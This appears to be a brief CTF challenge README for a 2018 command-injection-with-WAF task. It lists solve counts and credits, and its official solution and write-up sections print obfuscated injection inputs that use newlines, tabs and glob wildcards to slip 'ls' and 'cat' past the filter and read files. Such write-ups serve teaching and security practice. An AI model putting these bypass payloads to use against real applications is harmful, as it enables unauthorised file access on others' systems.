### Summary
Command injection with WAF

### Info
[Source code](../tree/master/2018/PHPofPHP)

Solved: 3 / 17

* Challenge idea is from [samueltangz](https://github.com/samueltangz)
* Samuel suggested to ban two consecutive letters in the input, but I didn't
  * Then some teams used `dir`... that looks like something from Windows...

### Official Solution
* `\n/*/?s\t/` => `ls /`
* `\n/*/?s\t/t*` => `ls /t*`
* `\n/*/c?t\t/t*/*` => `cat /t*/*`

### Write-ups
`cat /d*/n*`